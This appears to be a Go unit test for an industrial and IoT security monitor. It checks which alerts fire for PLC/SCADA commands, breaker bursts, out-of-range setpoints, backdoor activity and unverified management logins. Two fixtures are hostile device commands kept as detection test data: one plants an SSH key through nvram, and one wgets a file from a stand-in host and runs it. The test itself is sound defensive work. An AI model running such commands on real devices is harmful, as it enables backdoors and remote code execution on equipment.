package iot

import (
	"fmt"
	"slices"
	"testing"

	"github.com/1sec-project/1sec/internal/core"
	"github.com/rs/zerolog"
)

func TestPlantAndDeviceCommands(t *testing.T) {
	type d = map[string]any
	for _, c := range []struct {
		name, kind, ip string
		times          int
		details        func(i int) d
		want           string // "" means nothing at medium or above
	}{
		{"office computer writes", "plc_command", "10.1.0.5", 3, func(int) d {
			return d{"command": "write single coil", "target": "coil 7", "value": "0", "src_zone": "Corporate", "dst_zone": "control"}
		}, "ot_command_outside"},
		{"office computer reads", "plc_command", "10.1.0.5", 3, func(int) d {
			return d{"command": "read coils", "target": "coil 7", "src_zone": "corporate", "dst_zone": "control"}
		}, ""},
		{"operator writes", "scada_command", "10.9.0.5", 3, func(int) d {
			return d{"command": "write setpoint", "target": "tank level", "value": "40", "src_zone": "control", "dst_zone": "control", "operator": "m.ito"}
		}, ""},
		{"through a support program", "scada_command", "10.9.0.5", 1, func(int) d {
			return d{"command": "write setpoint", "target": "dose", "value": "4", "process_name": "AnyDesk.exe", "operator": "m.ito"}
		}, "ot_command_outside"},
		{"all breakers", "ot_command", "10.9.0.5", 14, func(i int) d {
			return d{"command": "select-execute", "target": fmt.Sprint("breaker ", i), "value": "OFF"}
		}, "ot_command_burst"},
		{"three breakers", "ot_command", "10.9.0.5", 9, func(i int) d {
			return d{"command": "select-execute", "target": fmt.Sprint("breaker ", i%3), "value": "OFF"}
		}, ""},
		{"value far too high", "scada_command", "10.9.0.5", 26, func(i int) d {
			v := 100 + i
			if i == 25 {
				v = 11100
			}
			return d{"command": "write setpoint", "target": "dose", "value": fmt.Sprint(v), "operator": "m.ito"}
		}, "ot_out_of_range"},
		{"value a little higher", "scada_command", "10.9.0.5", 26, func(i int) d {
			return d{"command": "write setpoint", "target": "dose", "value": fmt.Sprint(100 + i), "operator": "m.ito"}
		}, ""},
		{"login key added", "device_activity", "10.9.0.5", 1, func(int) d {
			return d{"device_id": "r1", "command": `nvram set sshd_authkeys="ssh-rsa AAAA"`}
		}, "device_backdoor"},
		{"file fetched and started", "device_activity", "10.9.0.5", 1, func(int) d {
			return d{"device_id": "r1", "command": "cd /tmp; wget http://192.0.2.1/a; chmod +x a; ./a"}
		}, "device_backdoor"},
		{"setting changed", "device_activity", "10.9.0.5", 1, func(int) d {
			return d{"device_id": "r1", "command": "nvram set wan_mtu=1492; nvram commit", "action": "config write"}
		}, ""},
		{"verified technician, no policy", "management_access", "10.9.0.5", 1, func(int) d {
			return d{"username": "net.okoye", "identity_verified": true, "target": "sw1", "action": "login accepted"}
		}, ""},
		{"unknown person, no policy", "management_access", "10.9.0.5", 1, func(int) d {
			return d{"target": "sw1", "action": "login accepted"}
		}, "management_access_denied"},
	} {
		t.Run(c.name, func(t *testing.T) {
			var got []string
			pipeline := core.NewAlertPipeline(zerolog.Nop(), 100)
			pipeline.AddHandler(func(a *core.Alert) {
				if a.Severity >= core.SeverityMedium {
					got = append(got, a.Type)
				}
			})
			s := New()
			if err := s.Start(t.Context(), nil, pipeline, core.DefaultConfig()); err != nil {
				t.Fatal(err)
			}
			defer s.Stop()
			for i := range c.times {
				e := core.NewSecurityEvent("test", c.kind, core.SeverityInfo, "x")
				e.SourceIP, e.Details = c.ip, c.details(i)
				if err := s.HandleEvent(e); err != nil {
					t.Fatal(err)
				}
			}
			if c.want == "" && len(got) > 0 || c.want != "" && !slices.Equal(got, []string{c.want}) {
				t.Errorf("got %v, want %q", got, c.want)
			}
		})
	}
}
